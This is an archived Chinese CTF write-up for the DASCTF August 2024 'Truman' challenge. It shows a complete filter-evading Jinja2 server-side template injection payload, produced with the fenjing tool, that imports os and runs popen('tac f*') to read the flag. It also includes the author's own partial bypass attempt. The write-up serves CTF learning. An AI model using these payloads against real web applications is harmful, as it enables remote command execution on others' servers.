---
title: DASCTF2024八月
author: baozongwi
blog_name: baozongwi's blog
blog_url: https://baozongwi.xyz/
source_url: https://baozongwi.xyz/p/dasctf-2024-august
published_at: '2024-08-25'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 0x01 前言 这次重复比赛了，但是还是可以看看那，nep坐牢了师傅们(哭) 0x02 题 Truman fuzz一下发现 [] \ . "" _ 没有了 而且过滤了很多的关键字 那么就构造payload来绕过吧
license: 版权归原作者所有
content_hash: sha256:9877d5d71d6fd408a7060e282ced7334e568c9ba935df54e8956fb6186624b60
---

> **原文标题**：DASCTF2024八月
> **作者 / 博客**：baozongwi（[baozongwi's blog](https://baozongwi.xyz/)）
> **原文链接**：<https://baozongwi.xyz/p/dasctf-2024-august>
> **发布日期**：2024-08-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 0x01 前言

这次重复比赛了，但是还是可以看看那，nep坐牢了师傅们(哭)

# 0x02 题

## Truman

`fuzz`一下发现

- `[]`
- `\`
- `.`
- `""`
- `_`

没有了

而且过滤了很多的关键字

那么就构造payload来绕过吧

我自己的话是卡在这一步了,小数点的`attr`无法绕过了，用不了`chr`,于是了解到`fenjing`这个工具

```shell
pip install fenjing
python -m fenjing webui
# python -m fenjing scan --url 'http://xxxx:xxx'
```

```
POST:
code={%set kx='OS'|lower%}{%set mn=lipsum|escape|batch(22)|first|last%}{%set gl=mn*2~'g''lobals'~mn*2%}{%set ge=mn*2~'g''etitem'~mn*2%}{%set bi=mn*2~'builtins'~mn*2%}{%set im=mn*2~'import'~mn*2%}{{((cycler|attr('next')|attr(gl)|attr(ge)(bi)|attr(ge)(im))(kx)|attr('p''open'))('tac f*')|attr('r''ead')()}}
```

最后得手了

其实我自己构造的时候是卡在了

```
{% set po=dict(po=a,p=a)|join%}{% set a=(()|select|string|list)|attr(po)(24)%}{% set ini = (a, a, ('in' + 'it'), a, a) | join %}{% set glo = (a, a, ('gl' + 'obals'), a, a) | join %}{% set geti = (a, a, ('ge' + 'titem'), a, a) | join %}{% set buil = (a, a, ('buil' + 'tins'), a, a) | join %}{% set x=(x|attr(ini)|attr(glo)|attr(geti))(buil)%}
```

最后那个小数点是怎么都绕不过，绕过的话我就直接`openflag`了

# 0x03 小结

不仅要会自己构造部分payload还要会合理的使用工具
